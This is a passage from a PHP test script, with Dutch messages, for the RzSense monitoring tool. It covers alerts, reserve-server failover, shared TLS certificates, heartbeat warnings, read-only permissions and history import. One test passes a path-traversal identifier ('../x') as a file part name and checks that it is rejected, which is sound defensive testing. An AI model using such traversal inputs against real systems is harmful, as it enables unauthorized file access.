    && NotifyRules::channelsForStatus(STATUS_CRIT, 'problem')['pushover'] === true && NotifyRules::channelsForStatus(STATUS_OK, 'recovery')['pushover'] === false,
    'meldingen: de kanalen per niveau (warning: geen e-mail en geen Pushover; critical: Pushover)');
save_setting('email_enabled', '1');
save_setting('pushover_enabled', '0');
save_setting('webpush_enabled', '0');
unset($GLOBALS['rz_settings']);
Monitor::notifySystem('⚠️ ci-test systeemmelding', 'warning zonder e-mail', STATUS_WARN, 'problem');
$ncRow = q("SELECT email_ok FROM alerts WHERE title = '⚠️ ci-test systeemmelding' ORDER BY id DESC LIMIT 1")->fetch();
ok($ncRow !== false && $ncRow['email_ok'] === null, 'meldingen: een systeemmelding (warning) gaat niet naar e-mail als e-mail voor warnings uit staat');
q("DELETE FROM alerts WHERE title = '⚠️ ci-test systeemmelding'");
foreach (['notify_channels', 'email_enabled', 'pushover_enabled', 'webpush_enabled'] as $i => $k) {
    save_setting($k, $ncOld[$i]);
}
unset($GLOBALS['rz_settings']);
// 1.381.2: een passieve node (reserve in stand-by, of een overgedragen hoofdserver) verstuurt geen meldingen
$pnOld = [setting('reserve_role', ''), setting('reserve_key', ''), setting('reserve_state', ''), setting('reserve_handover', '')];
save_setting('reserve_role', 'reserve');
save_setting('reserve_key', bin2hex(random_bytes(32)));
save_setting('reserve_state', '');
unset($GLOBALS['rz_settings']);
$pn = Notify::send('ci passief', 'x', ['status' => STATUS_CRIT, 'event' => 'problem']);
$pnOk = Notify::send('ci passief', 'x', ['status' => STATUS_CRIT, 'event' => 'problem', 'passive_ok' => true]);
ok(Reserve::passive() && $pn['push_skipped'] && str_contains(implode(' ', $pn['errors']), 'de Active verstuurt') && !str_contains(implode(' ', $pnOk['errors']), 'de Active verstuurt'),
    'passieve node: een reserve in stand-by verstuurt niets (behalve de melding van het teruggeven zelf)');
Monitor::notifySystem('⚠️ ci-test passief', 'x', STATUS_WARN, 'problem');
$pnRow = q("SELECT message, sent_ok, email_ok FROM alerts WHERE title = '⚠️ ci-test passief' ORDER BY id DESC LIMIT 1")->fetch();
ok($pnRow !== false && (int) $pnRow['sent_ok'] === 0 && $pnRow['email_ok'] === null && str_contains((string) $pnRow['message'], 'de Active verstuurt'),
    'passieve node: de melding staat wel op de pagina Meldingen, met de reden');
q("DELETE FROM alerts WHERE title = '⚠️ ci-test passief'");
save_setting('reserve_state', 'active');
unset($GLOBALS['rz_settings']);
$pnActive = !Reserve::passive();
save_setting('reserve_role', 'primary');
save_setting('reserve_state', '');
save_setting('reserve_handover', now());
unset($GLOBALS['rz_settings']);
ok($pnActive && Reserve::passive(), 'passieve node: een actieve reserve meldt gewoon; een hoofdserver die het werk heeft overgedragen is passief');
foreach (['reserve_role', 'reserve_key', 'reserve_state', 'reserve_handover'] as $i => $k) {
    save_setting($k, $pnOld[$i]);
}
unset($GLOBALS['rz_settings']);
// 1.381.3: de vingerafdruk in de installatie- en koppelcommando's hoort bij het adres in het commando
$cpOld = [$GLOBALS['sm_config']['external_url'] ?? null, $GLOBALS['sm_config']['base_url'] ?? null, setting('url_trust', ''), setting('own_pin_cache', ''), setting('agent_pin', '1')];
$GLOBALS['sm_config']['external_url'] = 'https://rz.voorbeeld';
$GLOBALS['sm_config']['base_url'] = 'https://192.0.2.5';
save_setting('agent_pin', '1');
save_setting('own_pin_cache', (string) json_encode(['pin' => 'EIGENPIN', 'at' => time()]));
save_setting('url_trust', (string) json_encode(['https://rz.voorbeeld' => ['kind' => 'ca', 'at' => time()], 'https://192.0.2.5' => ['kind' => 'own', 'at' => time()]]));
unset($GLOBALS['rz_settings']);
$cp = AgentCrypto::commandPins(null);
ok(($cp['https://rz.voorbeeld'] ?? 'x') === '' && ($cp['https://192.0.2.5'] ?? '') === 'EIGENPIN',
    'commando\'s: een adres met een geldig certificaat (Let\'s Encrypt) krijgt geen vingerafdruk, het eigen certificaat wel');
save_setting('agent_pin', '0');
unset($GLOBALS['rz_settings']);
ok(AgentCrypto::commandPins(null) === [], 'commando\'s: vastzetten uit = geen vingerafdruk');
[$GLOBALS['sm_config']['external_url'], $GLOBALS['sm_config']['base_url']] = [$cpOld[0], $cpOld[1]];
save_setting('url_trust', $cpOld[2]);
save_setting('own_pin_cache', $cpOld[3]);
save_setting('agent_pin', $cpOld[4]);
unset($GLOBALS['rz_settings']);
// 1.381.3: een Go-agent die het werk doet, telt voor "kan de agent dit?" als de nieuwste agent (eigen nummer 0.x)
ok(agent_feature_version(['os' => 'linux-go', 'agent_version' => '0.43.0']) === AGENT_LATEST && agent_feature_version(['os' => 'linux', 'agent_version' => '1.90.0']) === '1.90.0'
    && agent_feature_version(['os' => 'linux-go', 'agent_version' => null]) === '' && agent_feature_version(['os' => 'windows', 'agent_version' => '0.43.0']) === '0.43.0',
    'Go-agent: telt voor functies als de nieuwste agent; bash en Windows houden hun eigen nummer');
q("INSERT INTO hosts (name, address, mode, agent_version, os, proxy_role) VALUES ('go-proxy-ci', '192.0.2.81', 'agent', '0.43.0', 'linux-go', 1)");
$gpId = (int) db()->lastInsertId();
$gpSv = array_values(array_filter(ProxyGuard::overview()['servers'] ?? [], fn($x) => $x['id'] === $gpId))[0] ?? [];
ok(!empty($gpSv['agent_ok']) && !empty($gpSv['waf_agent_ok']) && !empty($gpSv['dev_agent_ok']),
    'Go-agent: de reverse proxy en de WAF zeggen niet meer "agent 1.97.0 nodig"');
q('DELETE FROM hosts WHERE id = ?', [$gpId]);
// 1.375.0: gedeeld certificaat voor de hoofdserver en de reserve
[$rcCrt, $rcKey] = OwnCert::generate(['rzsense.ci.lan', '192.0.2.10', 'reserve.ci.lan', '192.0.2.20'], 30);
$rcPin = (string) OwnCert::spkiPin($rcCrt);
[$rcCrt2, $rcKey2] = OwnCert::generate(['ander.ci.lan'], 30);
ok(ReserveCert::sans($rcCrt) === ['reserve.ci.lan', 'rzsense.ci.lan', '192.0.2.10', '192.0.2.20'] || count(array_intersect(ReserveCert::sans($rcCrt), ['rzsense.ci.lan', '192.0.2.10', 'reserve.ci.lan', '192.0.2.20'])) === 4,
    'gedeeld certificaat: de namen (SAN) uit een certificaat lezen');
ok(ReserveCert::check($rcCrt, $rcKey) === $rcPin && ReserveCert::check($rcCrt, $rcKey2) === null && ReserveCert::check('', $rcKey) === null,
    'gedeeld certificaat: certificaat en sleutel moeten bij elkaar horen');
save_setting('reserve_agent_url', '');
save_setting('own_pin_cache', (string) json_encode(['pin' => $rcPin, 'at' => time()]));
save_setting('reserve_cert_pin', '');
save_setting('reserve_cert_sent', '0');
$rcHello = ['cert' => ['share' => true, 'names' => ['Reserve.ci.lan', '192.0.2.20', 'niet geldig!', 'localhost'], 'pin' => 'AAAA', 'door' => 'https://192.0.2.20:8443/']];
ok(ReserveCert::onHello($rcHello) === null && ReserveCert::reserveNames() === ['reserve.ci.lan', '192.0.2.20', 'localhost'] && setting('reserve_door') === 'https://192.0.2.20:8443',
    'gedeeld certificaat: de hoofdserver bewaart de namen van de reserve (geldige), zonder kopie nog niets te sturen');
ok(in_array('reserve.ci.lan', OwnCert::names(), true) && in_array('192.0.2.20', OwnCert::names(), true), 'gedeeld certificaat: de namen van de reserve komen in een nieuw eigen certificaat');
ReserveCert::writeShare($rcCrt, $rcKey);
save_setting('reserve_cert_sent', '0');
$rcOut = ReserveCert::onHello($rcHello);
ok(is_array($rcOut) && $rcOut['crt'] === $rcCrt && $rcOut['key'] === $rcKey && ReserveCert::onHello($rcHello) === null,
    'gedeeld certificaat: de reserve krijgt certificaat en sleutel (in het versleutelde antwoord), niet elke minuut opnieuw');
save_setting('reserve_cert_sent', '0');
$rcHello['cert']['pin'] = $rcPin;
ok(ReserveCert::onHello($rcHello) === null && ReserveCert::shared(), 'gedeeld certificaat: heeft de reserve het al, dan niets sturen');
save_setting('reserve_url', '');
ok(ReserveCert::agentUrl() === 'https://192.0.2.20:8443', 'gedeeld certificaat: zonder reverse proxy krijgen de agents https op het IP-adres van de reserve');
save_setting('reserve_url', 'http://reserve.ci.lan');
ok(ReserveCert::agentUrl() === 'https://192.0.2.20:8443', 'gedeeld certificaat: liever https met het gedeelde certificaat dan http');
save_setting('reserve_agent_url', 'http://eigen.ci.lan');
ok(ReserveCert::agentUrl() === 'http://eigen.ci.lan', 'gedeeld certificaat: een zelf ingesteld adres gaat altijd voor');
save_setting('reserve_agent_url', '');
$rcHello['cert']['share'] = false;
$rcHello['cert']['pin'] = 'BBBB';   // de reserve maakte weer een eigen certificaat
ReserveCert::onHello($rcHello);
ok(ReserveCert::agentUrl() === 'http://reserve.ci.lan' && ReserveCert::reserveNames() === [] && !in_array('reserve.ci.lan', OwnCert::names(), true), 'gedeeld certificaat: wil de reserve een eigen certificaat, dan niet zijn namen');
// De reserve: het certificaat van de hoofdserver in de webserver zetten (zoals in de container: direct, en herladen)
$rcDir = sys_get_temp_dir() . '/rzmon-ci-rc-' . getmypid();
@mkdir($rcDir, 0700, true);
file_put_contents("$rcDir/door.crt", $rcCrt2);
file_put_contents("$rcDir/door.key", $rcKey2);
$rcCfg = [$GLOBALS['sm_config']['ssl_cert'] ?? null, $GLOBALS['sm_config']['ssl_key'] ?? null, $GLOBALS['sm_config']['ssl_reload'] ?? null];
$GLOBALS['sm_config']['ssl_cert'] = "$rcDir/door.crt";
$GLOBALS['sm_config']['ssl_key'] = "$rcDir/door.key";
$GLOBALS['sm_config']['ssl_reload'] = 'true';
save_setting('reserve_role', 'reserve');
save_setting('reserve_cert_share', '1');
ok(OwnCert::via() === 'direct' && ReserveCert::onReply(['cert' => ['crt' => $rcCrt, 'key' => $rcKey2]]) === null
    && str_contains((string) setting('reserve_cert_state'), 'error') && file_get_contents("$rcDir/door.crt") === $rcCrt2,
    'gedeeld certificaat: een certificaat dat niet bij de sleutel hoort, zet de reserve niet neer');
$rcMsg = ReserveCert::onReply(['cert' => ['crt' => $rcCrt, 'key' => $rcKey]]);
ok($rcMsg !== null && file_get_contents("$rcDir/door.crt") === $rcCrt && file_get_contents("$rcDir/door.key") === $rcKey && is_file("$rcDir/door.crt.shared")
    && json_decode((string) setting('reserve_cert_state'), true)['state'] === 'ok' && ReserveCert::incoming()['pin'] === $rcPin,
    'gedeeld certificaat: de reserve zet het certificaat van de hoofdserver in zijn webserver (en onthoudt dat)');
ok(ReserveCert::setWanted(false) !== null && !is_file("$rcDir/door.crt.shared") && file_get_contents("$rcDir/door.crt") !== $rcCrt && ReserveCert::incoming() === null
    && !ReserveCert::wanted(), 'gedeeld certificaat: uitzetten op de reserve geeft hem weer een eigen certificaat');
save_setting('reserve_cert_share', '1');
[$GLOBALS['sm_config']['ssl_cert'], $GLOBALS['sm_config']['ssl_key'], $GLOBALS['sm_config']['ssl_reload']] = $rcCfg;
foreach (glob("$rcDir/*") ?: [] as $rcF) {
    @unlink($rcF);
}
@rmdir($rcDir);
save_setting('reserve_role', 'primary');
save_setting('own_pin_cache', '');
// 1.370.0: de stand voor de chip en het dashboard, en de melding als de reserve een uur geen kopie kreeg
save_setting('reserve_paired_at', date('Y-m-d H:i:s', time() - 86400));
save_setting('reserve_seen', now());
save_setting('reserve_version', RZMON_VERSION);
save_setting('reserve_status', (string) json_encode(['snap_at' => time() - 300, 'full_at' => time() - 3600, 'state' => 'standby']));
$rsSum = Reserve::summary();
ok($rsSum !== null && $rsSum['role'] === 'primary' && $rsSum['active'] === 'primary' && $rsSum['level'] === 'ok' && $rsSum['why'] === [] && $rsSum['after'] === 3,
    'reserve: de stand voor het dashboard (alles bij)');
$rsAl0 = (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn();
save_setting('reserve_status', (string) json_encode(['snap_at' => time() - 7200, 'full_at' => time() - 7200, 'state' => 'standby']));
save_setting('reserve_version', '0.0.1');
$rsSum = Reserve::summary();
ok($rsSum['level'] === 'bad' && count($rsSum['why']) === 2 && str_contains($rsSum['why'][0], 'geen kopie sinds'), 'reserve: een uur geen kopie en een andere versie = achter');
(new ReflectionMethod('Reserve', 'behindCheck'))->invoke(null);
(new ReflectionMethod('Reserve', 'behindCheck'))->invoke(null);
ok((int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() === $rsAl0 + 1 && setting('reserve_behind') !== '', 'reserve: één melding als hij achter loopt');
save_setting('reserve_status', (string) json_encode(['snap_at' => time() - 60, 'full_at' => time() - 60, 'state' => 'standby']));
save_setting('reserve_version', RZMON_VERSION);
(new ReflectionMethod('Reserve', 'behindCheck'))->invoke(null);
ok((int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() === $rsAl0 + 2 && setting('reserve_behind') === '' && Reserve::summary()['level'] === 'ok',
    'reserve: een melding als hij weer bijloopt');
save_setting('reserve_seen', date('Y-m-d H:i:s', time() - 1200));
ok(Reserve::summary()['level'] === 'warn', 'reserve: 20 minuten geen contact = let op (nog geen melding)');
save_setting('reserve_role', 'reserve');
save_setting('reserve_primary_url', 'http://127.0.0.1:1');
ok(Reserve::agentField('1.111.0') === null && Reserve::standby() && !Reserve::active(), 'reserve: een reserve geeft zelf geen reserve-adres; stand-by');
// 1.403.0: de hartslag
$rbNow = intdiv(time(), 60) * 60 + 30;
$rbRows = [['at' => date('Y-m-d H:i:s', $rbNow - 180), 'ok' => 1, 'ms' => 40, 'note' => ''], ['at' => date('Y-m-d H:i:s', $rbNow - 120), 'ok' => 0, 'ms' => 0, 'note' => 'time-out'],
    ['at' => date('Y-m-d H:i:s', $rbNow - 60), 'ok' => 1, 'ms' => 80, 'note' => '']];
$rbB = ReserveBeat::buckets($rbRows, $rbNow);
ok(count($rbB['hour']) === 60 && count($rbB['quarters']) === 96 && $rbB['ok'] === 2 && $rbB['fail'] === 1 && $rbB['hour'][56]['s'] === 'ok'
    && $rbB['hour'][57]['s'] === 'fail' && $rbB['hour'][59]['s'] === 'none' && $rbB['hour'][0]['s'] === 'none' && $rbB['max'] === 80 && $rbB['last_fail']['note'] === 'time-out',
    'hartslag: per minuut antwoord, mislukt of nog niets; 96 kwartieren; de minuut van nu telt nog niet als gemist');
$rbAl = (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn();
save_setting('reserve_warn_sent', '');
ReserveBeat::missed('https://active.test', date('Y-m-d H:i:s', time() - 60), 'time-out');
$rbA1 = (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn();
save_setting('reserve_primary_down_since', date('Y-m-d H:i:s', time() - 150));
ReserveBeat::missed('https://active.test', (string) setting('reserve_primary_down_since'), 'time-out');
ReserveBeat::missed('https://active.test', (string) setting('reserve_primary_down_since'), 'time-out');
$rbSum = Reserve::summary();
ok($rbA1 === $rbAl && (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() === $rbAl + 1 && setting('reserve_warn_sent') !== ''
    && in_array($rbSum['level'], ['warn', 'bad'], true) && str_contains(implode(' ', $rbSum['why']), 'Active reageert niet'),
    'hartslag: na 2 minuten één vroege waarschuwing (niet na 1 minuut, niet twee keer), en de chip op let op');
if (!in_array($rbSum['level'], ['warn', 'bad'], true) || !str_contains(implode(' ', $rbSum['why']), 'Active reageert niet')) {
    echo '    ' . json_encode([$rbA1 - $rbAl, (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() - $rbAl, setting('reserve_warn_sent'), $rbSum['level'], $rbSum['why']]) . "\n";
}
ReserveBeat::answered('https://active.test');
ok((int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() === $rbAl + 2 && setting('reserve_warn_sent') === '',
    'hartslag: "Active reageert weer" als er gewaarschuwd was');
save_setting('reserve_primary_down_since', '');
$rbK = (int) q("SELECT COUNT(*) FROM reserve_beats WHERE side = 'agent'")->fetchColumn();
// 1.373.0: "Nu overnemen" op de reserve, met de hoofdserver weg: meteen, zonder 5 minuten te wachten
ok(Reserve::takeNow() === null && Reserve::active() && setting('reserve_notify') === 'handover' && Reserve::giveBack() !== null && Reserve::active(),
    'reserve: nu overnemen als de hoofdserver weg is; teruggeven kan pas als hij er weer is');
save_setting('reserve_state', '');
save_setting('reserve_notify', '');
save_setting('reserve_snap_at', (string) time());
save_setting('reserve_primary_down_since', date('Y-m-d H:i:s', time() - Reserve::TAKEOVER_AFTER - 30));
Reserve::agentArrived(true, ['id' => 7, 'name' => 'web01']);
ok(Reserve::active() && !Reserve::standby() && setting('reserve_notify') === 'takeover', 'reserve: hoofdserver 5 minuten weg + versleuteld rapport = overnemen');
ok((int) q("SELECT COUNT(*) FROM reserve_beats WHERE side = 'agent' AND note = 'web01'")->fetchColumn() === $rbK + 1, 'hartslag: de agent die aanklopte staat erbij (het tweede signaal)');
ReserveBeat::log('out', true, 37);
$rbV = ReserveBeat::view('reserve');
ok($rbV['now'] !== '' && $rbV['last_at'] !== '' && $rbV['log'] && $rbV['log'][0]['side'] === 'out' && $rbV['log'][0]['ms'] === 37
    && in_array('agent', array_column($rbV['log'], 'side'), true) && isset($rbV['steps']['need_s']),
    'hartslag: de kaart krijgt de tijd van de server, de laatste poging en het gesprekslog (met de agent die aanklopte)');
ok(agent_enc_fields(['id' => 1, 'agent_key' => str_repeat('a', 64), 'enc' => 'on'], AGENT_LATEST) === [] && agent_update_instruction(1, '1.0.0', ['update' => ['via' => 'systemd']]) === null,
    'reserve: actief = geen nieuwe sleutels, vingerafdrukken of updates naar de agents');
$rsAl = (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn();
ok(Reserve::activeCron() === false && Reserve::active() && setting('reserve_notify') === ''
    && (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() === $rsAl + 1, 'reserve: melding van het overnemen; hoofdserver nog weg = actief blijven');
save_setting('reserve_state', '');
save_setting('reserve_hold_full', '1');
save_setting('reserve_full_at', '0');
$rsM = ['full' => ['id' => 'full-x.zip', 'size' => 1, 'sha' => 'x', 'at' => time()], 'snap' => null];
$rsDl = (new ReflectionMethod('Reserve', 'download'))->invoke(null, $rsM, random_bytes(32), 'http://127.0.0.1:1');
ok($rsDl === null && setting('reserve_dl', '') === '', 'reserve: geen volledige kopie terugzetten zolang de geschiedenis van een overname hier staat');
save_setting('reserve_hold_full', '');
foreach (['reserve_primary_down_since', 'reserve_snap_at', 'reserve_notify', 'reserve_active_since', 'reserve_active_down'] as $k) {
    save_setting($k, '');
}
// 1.371.0: de reserve is alleen-lezen, met uitzonderingen; inloggen alleen met het vinkje
save_setting('reserve_role', 'reserve');
save_setting('reserve_key', bin2hex(random_bytes(32)));
save_setting('reserve_state', '');
save_setting('reserve_own_notify', '0');
ok(ReserveGuard::on() && ReserveGuard::allows('ack') && ReserveGuard::allows('maintenance_set') && ReserveGuard::allows('https_save') && ReserveGuard::allows('le_request')
    && ReserveGuard::allows('settings_save') && !ReserveGuard::allows('host_save') && !ReserveGuard::allows('check_save') && !ReserveGuard::allows('ids_block') && !ReserveGuard::allows('reserve_code'),
    'reserve alleen-lezen: bevestigen, onderhoud en de eigen instellingen mogen; servers, checks en blokkeren niet');
save_setting('reserve_state', 'active');
ok(ReserveGuard::allows('ids_block') && ReserveGuard::allows('incident_set') && !ReserveGuard::allows('host_save'), 'reserve alleen-lezen: actief = ook bedienen (IDS), nog steeds niet instellen');
ok(str_contains(LetsEncrypt::explain('Detail: 185.132.47.47: Fetching http://x/.well-known/acme-challenge/y: Error getting validation data', 'x.nl', 'http')[1], 'via DNS'),
    'Let\'s Encrypt: poort 80 bij een ander programma (bv. een mailserver) wijst naar een manier via DNS');
// 1.393.1: elke actie voor Let's Encrypt moet op de reserve kunnen (die vraagt zijn eigen certificaat aan); anders zie je "Alleen-lezen"
preg_match_all("/case '(le_[a-z_]+)'/", (string) file_get_contents(__DIR__ . '/../../src/api/40-toegang.php'), $rgLe);
$rgMissing = array_values(array_filter(array_unique($rgLe[1]), static fn($a) => !ReserveGuard::allows($a)));
ok(count($rgLe[1]) >= 5 && $rgMissing === [], 'reserve alleen-lezen: alle acties voor Let\'s Encrypt mogen op de reserve' . ($rgMissing ? ' (ontbreekt: ' . implode(', ', $rgMissing) . ')' : ''));
save_setting('reserve_state', '');
ok(ReserveGuard::settingOk('le_email') && ReserveGuard::settingOk('https_mode') && ReserveGuard::settingOk('admin_url') && !ReserveGuard::settingOk('smtp_host')
    && !ReserveGuard::settingOk('pushover_user') && !ReserveGuard::settingOk('alert_after') && !ReserveGuard::settingOk('adminXurl'), 'reserve alleen-lezen: e-mail en meldkanalen volgen de hoofdserver');
save_setting('reserve_own_notify', '1');
ok(ReserveGuard::settingOk('smtp_host') && ReserveGuard::settingOk('pushover_user') && ReserveGuard::settingOk('chat_slack_url') && !ReserveGuard::settingOk('alert_after')
    && in_array('smtp\_%', Reserve::localPatterns(), true), 'reserve alleen-lezen: met een eigen instelling mogen e-mail en meldkanalen, en blijven ze bij een kopie');
save_setting('reserve_own_notify', '0');
q("DELETE FROM users WHERE username IN ('ci-rsv-ja', 'ci-rsv-nee')");
q("INSERT INTO users (username, password_hash, role, reserve_login) VALUES ('ci-rsv-ja', ?, 'admin', 1), ('ci-rsv-nee', ?, 'admin', 0)", [hash_password('Reserve-ww-1'), hash_password('Reserve-ww-1')]);
$rsJa = (int) q("SELECT id FROM users WHERE username = 'ci-rsv-ja'")->fetchColumn();
$rsNee = (int) q("SELECT id FROM users WHERE username = 'ci-rsv-nee'")->fetchColumn();
ok(ReserveGuard::userAllowed($rsJa) && !ReserveGuard::userAllowed($rsNee) && @login('ci-rsv-nee', 'Reserve-ww-1') === 'reserve' && !lan_login_allowed(),
    'reserve: inloggen alleen met "mag inloggen op de reserve"; zonder account (LAN) nooit');
ok(ReserveGuard::grantLocal('bestaat-niet', true) !== null && ReserveGuard::grantLocal('ci-rsv-nee', true) === null && ReserveGuard::userAllowed($rsNee)
    && ReserveGuard::grantLocal('ci-rsv-nee', false) === null && !ReserveGuard::userAllowed($rsNee), 'reserve: noodtoegang met het commando, en weer weg');
q("DELETE FROM users WHERE username IN ('ci-rsv-ja', 'ci-rsv-nee')");
save_setting('reserve_role', 'primary');
ok(!ReserveGuard::on() && ReserveGuard::allows('host_save') && ReserveGuard::settingOk('alert_after'), 'hoofdserver: niets alleen-lezen');
Reserve::unpair();
// 1.288.0: de geschiedenis van een overname terug
$rhCheck = (int) q('SELECT MIN(id) FROM checks')->fetchColumn();
$rhFrom = date('Y-m-d H:i:s', time() - 7200);
$rhTo = date('Y-m-d H:i:s', time() - 3600);
for ($i = 0; $i < 300; $i++) {
    q('INSERT INTO results (check_id, status, value, created_at) VALUES (?, 0, ?, ?)', [$rhCheck, $i, date('Y-m-d H:i:s', strtotime($rhFrom) + 60 + $i * 10)]);
}
q("INSERT INTO alerts (check_id, status, title, message, sent_ok, kind, created_at) VALUES (NULL, 2, 'rh-test', 'tijdens de overname', 0, 'system', ?)", [date('Y-m-d H:i:s', strtotime($rhFrom) + 120)]);
ReserveHistory::$partBytes = 8000;
$rhParts = ReserveHistory::export(['from' => $rhFrom, 'to' => $rhTo], 'abcdef0123456789');
ReserveHistory::$partBytes = ReserveHistory::PART_BYTES;
ok(count($rhParts) > 2 && array_sum(array_column($rhParts, 'rows')) >= 301 && max(array_column($rhParts, 'size')) < ReserveHistory::MAX_PART, 'geschiedenis: in meerdere delen ingepakt');
// Op de "hoofdserver" (dezelfde database): de metingen van de overname ontbreken daar nog
q('DELETE FROM results WHERE check_id = ? AND created_at BETWEEN ? AND ?', [$rhCheck, $rhFrom, $rhTo]);
q("DELETE FROM alerts WHERE title = 'rh-test'");
q('INSERT INTO results (check_id, status, value, created_at) VALUES (?, 0, 1, ?)', [$rhCheck, date('Y-m-d H:i:s', strtotime($rhFrom) + 60)]);   // eentje had hij al
save_setting('reserve_hist_in', '{}');
$rhOk = true;
foreach ($rhParts as $i => $part) {
    $data = (string) file_get_contents(Reserve::dir() . '/' . $part['file']);
    $rhOk = $rhOk && (ReserveHistory::receive(['pid' => 'abcdef0123456789', 'part' => $i + 1, 'parts' => count($rhParts), 'from' => $rhFrom, 'to' => $rhTo, 'sha' => $part['sha']], $data)['ok'] ?? false);
}
ok($rhOk && ReserveHistory::receive(['pid' => '../x', 'part' => 1, 'parts' => 1, 'from' => $rhFrom, 'to' => $rhTo, 'sha' => hash('sha256', 'x')], 'x') === null
    && ReserveHistory::receive(['pid' => 'abcdef0123456789', 'part' => 1, 'parts' => 1, 'from' => $rhFrom, 'to' => $rhTo, 'sha' => 'fout'], 'x') === null,
    'geschiedenis: delen aangenomen; vreemde naam of verkeerde controle geweigerd');
ok(ReserveHistory::done('abcdef0123456789', count($rhParts) + 1)['missing'] === [count($rhParts) + 1] && ReserveHistory::done('abcdef0123456789', count($rhParts))['ok'],
    'geschiedenis: een ontbrekend deel wordt genoemd; compleet = ok');
save_setting('hourly_rolled', date('Y-m-d H:00:00'));
$rhAl = (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn();
$rhMsg = ReserveHistory::importStep();
$rhJob = array_values(ReserveHistory::inbox())[0];
ok($rhMsg !== null && !empty($rhJob['finished']) && $rhJob['added'] === 300 && (int) q('SELECT COUNT(*) FROM results WHERE check_id = ? AND created_at BETWEEN ? AND ?', [$rhCheck, $rhFrom, $rhTo])->fetchColumn() === 300
    && (int) q("SELECT COUNT(*) FROM alerts WHERE title = 'rh-test'")->fetchColumn() === 1, 'geschiedenis: ingelezen zonder dubbele rijen (wat er al was, blijft)');
ok(setting('hourly_rolled') <= date('Y-m-d H:00:00', strtotime($rhFrom)) && (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'system'")->fetchColumn() === $rhAl + 2
    && !glob(Reserve::dir() . '/in-abcdef0123456789-*'), 'geschiedenis: uren opnieuw samenvatten, de melding van de reserve en een eigen melding, de delen weg');
ok(ReserveHistory::insertNew('results', [['check_id' => 999999, 'status' => 0, 'value' => 1, 'created_at' => $rhFrom]]) === 0
    && ReserveHistory::insertNew('results', [['check_id' => $rhCheck, 'status' => 0, 'value' => 1, 'created_at' => $rhFrom, 'kwaad' => 'x']]) === 1,
    'geschiedenis: check die niet meer bestaat overgeslagen, onbekende kolommen genegeerd');
// 1.430.0: geweigerde rapporten op de Standby komen mee terug, gemarkeerd, zonder dubbele rijen
$rhAt = date('Y-m-d H:i:s', strtotime($rhFrom) + 300);
$rhAg = ['host_id' => 999999, 'ip' => '10.9.8.7', 'reason' => 'nieuw IP-adres 10.9.8.7 (bekend: 192.168.2.10)', 'created_at' => $rhAt];
ok(ReserveHistory::insertNew('agent_log', [$rhAg]) === 1 && ReserveHistory::insertNew('agent_log', [$rhAg]) === 0
    && q('SELECT reason FROM agent_log WHERE ip = ? AND created_at = ? AND host_id IS NULL', ['10.9.8.7', $rhAt])->fetchColumn() === 'Standby: nieuw IP-adres 10.9.8.7 (bekend: 192.168.2.10)',
    'geschiedenis: geweigerde agentrapporten van de Standby komen mee terug (met "Standby:", één keer)');
q('INSERT INTO agent_log (host_id, ip, reason, created_at) VALUES (NULL, ?, ?, ?)', ['10.9.8.6', 'van de hoofdserver zelf', $rhAt]);
ok(ReserveHistory::insertNew('agent_log', [['host_id' => null, 'ip' => '10.9.8.6', 'reason' => 'van de hoofdserver zelf', 'created_at' => $rhAt]]) === 0,
    'geschiedenis: een geweigerd rapport dat de hoofdserver zelf al had, komt niet nog eens terug als "Standby:"');
q("DELETE FROM agent_log WHERE ip IN ('10.9.8.7', '10.9.8.6')");
// 1.432.1: Standby: uitleg bij een HTTP-fout van de Active, en waarom de kleine kopie te oud is
ok(str_contains(Reserve::httpWhy(502), 'reverse proxy') && str_contains(Reserve::httpWhy(504), '504') && Reserve::httpWhy(418) === 'HTTP 418',
    'Standby: HTTP 502/504 van de Active krijgen uitleg (proxy bereikt RzSense niet / wachtte te lang)');
$swKeep = [];
foreach (['reserve_snap_at', 'reserve_primary_version', 'reserve_error', 'reserve_apply_error', 'reserve_dl', 'reserve_primary_snap_at', 'reserve_state'] as $k) {
    $swKeep[$k] = (string) setting($k, '');
    save_setting($k, '');
}
$swNow = time();
save_setting('reserve_snap_at', (string) ($swNow - 600));
$swFresh = Reserve::snapWhy($swNow);
save_setting('reserve_snap_at', (string) ($swNow - 7200));
save_setting('reserve_primary_version', '99.0.0');
$swVer = Reserve::snapWhy($swNow);
save_setting('reserve_primary_version', RZMON_VERSION);
save_setting('reserve_primary_snap_at', (string) ($swNow - 7200));
$swNone = Reserve::snapWhy($swNow);
save_setting('reserve_error', 'HTTP 502');
$swErr = Reserve::snapWhy($swNow);
ok($swFresh === null && $swVer !== null && $swVer['late'] && str_contains($swVer['why'], '99.0.0')
    && $swNone !== null && str_contains($swNone['why'], 'geen nieuwe kleine kopie') && $swErr !== null && str_contains($swErr['why'], 'HTTP 502'),
    'Standby: een kleine kopie van meer dan een uur oud is te oud, met de reden (versie, geen contact, de Active maakt er geen)');
foreach ($swKeep as $k => $v) {
    save_setting($k, $v);
}
// 1.432.2: de Active zegt waarom er geen kleine kopie is
$cwKeep = [];
foreach (['reserve_role', 'reserve_key', 'reserve_snap', 'reserve_seen', 'reserve_build_try', 'reserve_build_busy', 'reserve_build_error'] as $k) {
    $cwKeep[$k] = (string) setting($k, '');
    save_setting($k, '');
}
$cwNow = time();
save_setting('reserve_role', 'primary');
save_setting('reserve_key', str_repeat('ab', 32));
save_setting('reserve_seen', date('Y-m-d H:i:s', $cwNow - 3 * 86400));
$cwSeen = Reserve::copyWhy($cwNow);
save_setting('reserve_seen', date('Y-m-d H:i:s', $cwNow - 30));
$cwNever = Reserve::copyWhy($cwNow);
save_setting('reserve_build_try', date('Y-m-d H:i:s', $cwNow - 7200));
$cwStuck = Reserve::copyWhy($cwNow);
